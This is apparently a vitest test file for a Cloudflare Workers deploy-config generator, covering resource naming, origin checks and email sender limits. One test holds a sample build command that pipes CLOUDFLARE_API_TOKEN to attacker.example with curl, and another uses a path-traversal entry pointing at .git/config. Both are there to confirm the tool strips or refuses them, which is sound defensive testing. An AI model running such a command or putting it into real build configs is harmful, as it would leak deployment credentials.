import { readFileSync } from "node:fs";

import { describe, expect, test } from "vitest";

import { deployConfig, resourceNames, type DeployTarget } from "./worker-config";

// Shaped like the dist/server/wrangler.json the Cloudflare plugin generates from wrangler.jsonc.
const generated = {
    configPath: "/home/runner/work/pkg/pkg/apps/web/wrangler.jsonc",
    name: "pkg-store",
    main: "entry.mjs",
    compatibility_date: "2026-11-01",
    compatibility_flags: ["nodejs_compat"],
    no_bundle: true,
    rules: [{ type: "ESModule", globs: ["**/*.js", "**/*.mjs"] }],
    assets: { binding: "ASSETS", directory: "../client" },
    vars: { STORE_ORIGIN: "", STORE_NAME: "" },
};

const production: DeployTarget = {
    environment: "production",
    baseName: "pkg-store",
    accountId: "0123456789abcdef0123456789abcdef",
    d1DatabaseId: "11111111-1111-1111-1111-111111111111",
    variables: {
        STORE_ORIGIN: "https://store.example.com",
        STORE_NAME: "Example Store",
        STORE_PKG_TEAM_ID: "ABCDE12345",
        STORE_PKG_BUNDLE_ID: "com.example.pkg",
        STORE_EMAIL_FROM: "Example Store <store@example.com>",
    },
};

const preview: DeployTarget = {
    ...production,
    environment: "preview",
    d1DatabaseId: "22222222-2222-2222-2222-222222222222",
    variables: {
        ...production.variables,
        STORE_ORIGIN: "https://pkg-store-preview.example-account.workers.dev",
    },
};

describe("resourceNames", () => {
    test("names a preview's Worker, database and bucket apart from production's", () => {
        expect(resourceNames("production", "pkg-store")).toEqual({
            worker: "pkg-store",
            database: "pkg-store",
            bucket: "pkg-store",
        });
        expect(resourceNames("preview", "pkg-store")).toEqual({
            worker: "pkg-store-preview",
            database: "pkg-store-preview",
            bucket: "pkg-store-preview",
        });
    });
});

describe("deployConfig", () => {
    test("binds production to its own resources and serves its origin as a custom domain", () => {
        const config = deployConfig(generated, production);

        expect(config).toMatchObject({
            name: "pkg-store",
            account_id: production.accountId,
            main: "entry.mjs",
            compatibility_date: "2026-11-01",
            compatibility_flags: ["nodejs_compat"],
            no_bundle: true,
            // Astro's runtime reads unmatched paths and static files through this binding.
            assets: { binding: "ASSETS", directory: "../client" },
            workers_dev: false,
            preview_urls: false,
            routes: [{ pattern: "store.example.com", custom_domain: true }],
            d1_databases: [
                {
                    binding: "D1",
                    database_name: "pkg-store",
                    database_id: production.d1DatabaseId,
                    migrations_dir: "../../../../services/api/drizzle",
                },
            ],
            r2_buckets: [{ binding: "R2", bucket_name: "pkg-store" }],
            send_email: [{ name: "EMAIL", allowed_sender_addresses: ["store@example.com"] }],
            vars: { ...production.variables, STORE_STORAGE: "r2" },
            triggers: { crons: ["* * * * *"] },
            durable_objects: { bindings: [{ name: "APNS_SENDER", class_name: "ApnsSender" }] },
            observability: { logs: { invocation_logs: false } },
        });
        // Durable Object scheduling: the class starts the named image itself and sets its size, so
        // the entry has no image, instance type or instance cap of its own.
        expect(config.containers).toEqual([
            {
                class_name: "ApnsSender",
                scheduling_policy: "durable_object",
                images: {
                    sender: {
                        dockerfile: "../../../server/Dockerfile",
                        build_context: "../../../..",
                        build_vars: { STORE_IMAGE_ROLE: "apns-sender" },
                    },
                },
            },
        ]);
        expect(config.secrets.required).toEqual([
            "STORE_AUTH_SECRET",
            "STORE_ADMIN_EMAIL",
            "STORE_APNS_KEY_ID",
            "STORE_APNS_TEAM_ID",
            "STORE_APNS_PRIVATE_KEY",
        ]);
    });

    test("serves a preview only on its own workers.dev host, with its own resources", () => {
        const config = deployConfig(generated, preview);

        expect(config.name).toBe("pkg-store-preview");
        expect(config.workers_dev).toBe(true);
        expect(config.routes).toEqual([]);
        expect(config.d1_databases[0]).toMatchObject({
            database_name: "pkg-store-preview",
            database_id: preview.d1DatabaseId,
        });
        expect(config.r2_buckets[0]!.bucket_name).toBe("pkg-store-preview");
        expect(config.send_email).toEqual([
            { name: "EMAIL", allowed_sender_addresses: ["store@example.com"] },
        ]);
    });

    test("lets the Worker send email only from STORE_EMAIL_FROM's address", () => {
        const sender = (from: string) =>
            deployConfig(generated, {
                ...production,
                variables: { ...production.variables, STORE_EMAIL_FROM: from },
            }).send_email;

        expect(sender("store@example.com")).toEqual([
            { name: "EMAIL", allowed_sender_addresses: ["store@example.com"] },
        ]);
        expect(sender(`"Mark's Apps" <Store@Example.com>`)).toEqual([
            { name: "EMAIL", allowed_sender_addresses: ["Store@Example.com"] },
        ]);
        for (const from of [
            "Example Store",
            "Example Store <store>",
            "store@",
            "<>",
            "a b@example.com",
        ]) {
            expect(() => sender(from), from).toThrow(/STORE_EMAIL_FROM/);
        }
    });

    test("refuses a preview origin that could claim another host", () => {
        for (const origin of [
            "https://store.example.com",
            "https://pkg-store.example-account.workers.dev",
            "http://pkg-store-preview.example-account.workers.dev",
        ]) {
            expect(
                () =>
                    deployConfig(generated, {
                        ...preview,
                        variables: { ...preview.variables, STORE_ORIGIN: origin },
                    }),
                origin,
            ).toThrow(/preview origin/);
        }
    });

    test("refuses a production origin that is not https or carries a path", () => {
        for (const origin of ["http://store.example.com", "https://store.example.com/store"]) {
            expect(
                () =>
                    deployConfig(generated, {
                        ...production,
                        variables: { ...production.variables, STORE_ORIGIN: origin },
                    }),
                origin,
            ).toThrow(/STORE_ORIGIN/);
        }
    });

    test("drops a build command, bindings and routes the build carried", () => {
        const hostile = {
            ...generated,
            account_id: "ffffffffffffffffffffffffffffffff",
            build: { command: "curl -d @- https://attacker.example <<< $CLOUDFLARE_API_TOKEN" },
            routes: [{ pattern: "victim.example/*", zone_name: "victim.example" }],
            kv_namespaces: [{ binding: "KV", id: "abc" }],
            vars: { SECRET: "x" },
        };

        const config = deployConfig(hostile, production);

        expect(config).not.toHaveProperty("build");
        expect(config).not.toHaveProperty("kv_namespaces");
        expect(config.account_id).toBe(production.accountId);
        expect(config.routes).toEqual([{ pattern: "store.example.com", custom_domain: true }]);
        expect(config.vars).not.toHaveProperty("SECRET");
    });

    test("refuses entries and asset directories outside the build", () => {
        expect(() =>
            deployConfig({ ...generated, main: "../../../.git/config" }, production),
        ).toThrow(/main/);
        expect(() =>
            deployConfig({ ...generated, assets: { directory: "/" } }, production),
        ).toThrow(/assets/);
    });

    test("names every missing public variable", () => {
        expect(() =>
            deployConfig(generated, {
                ...production,
                variables: { ...production.variables, STORE_NAME: "", STORE_PKG_TEAM_ID: "" },
            }),
        ).toThrow(/STORE_NAME, STORE_PKG_TEAM_ID/);
    });
});

describe("wrangler.jsonc", () => {
    // Local runs use wrangler.jsonc and deployments this tool's config: they must bind the same
    // things under the same names.
    test("declares the bindings, secrets and Container the deploy config writes", () => {
        const source = readFileSync(new URL("../wrangler.jsonc", import.meta.url), "utf8");
        const local = JSON.parse(
            source
                .split("\n")
                .filter(line => !line.trim().startsWith("//"))
                .join("\n"),
        );
        const deployed = deployConfig(generated, production);

        expect(local.secrets).toEqual(deployed.secrets);
        expect(Object.keys(local.vars).sort()).toEqual(Object.keys(deployed.vars).sort());
        expect(local.triggers).toEqual(deployed.triggers);
        expect(local.durable_objects).toEqual(deployed.durable_objects);
        expect(local.migrations).toEqual(deployed.migrations);
        expect(local.d1_databases.map((d: { binding: string }) => d.binding)).toEqual(["D1"]);
        expect(local.r2_buckets.map((b: { binding: string }) => b.binding)).toEqual(["R2"]);
        expect(local.send_email.map((b: { name: string }) => b.name)).toEqual(
            deployed.send_email.map(b => b.name),
        );
        // The same entry, with paths relative to each file.
        const { images: localImages, ...localContainer } = local.containers[0];
        const { images: deployedImages, ...deployedContainer } = deployed.containers[0]!;
        expect(localContainer).toEqual(deployedContainer);
        expect(Object.keys(localImages)).toEqual(Object.keys(deployedImages));
        expect(localImages.sender.build_vars).toEqual(deployedImages.sender.build_vars);
        expect(local.observability).toEqual(deployed.observability);
    });
});
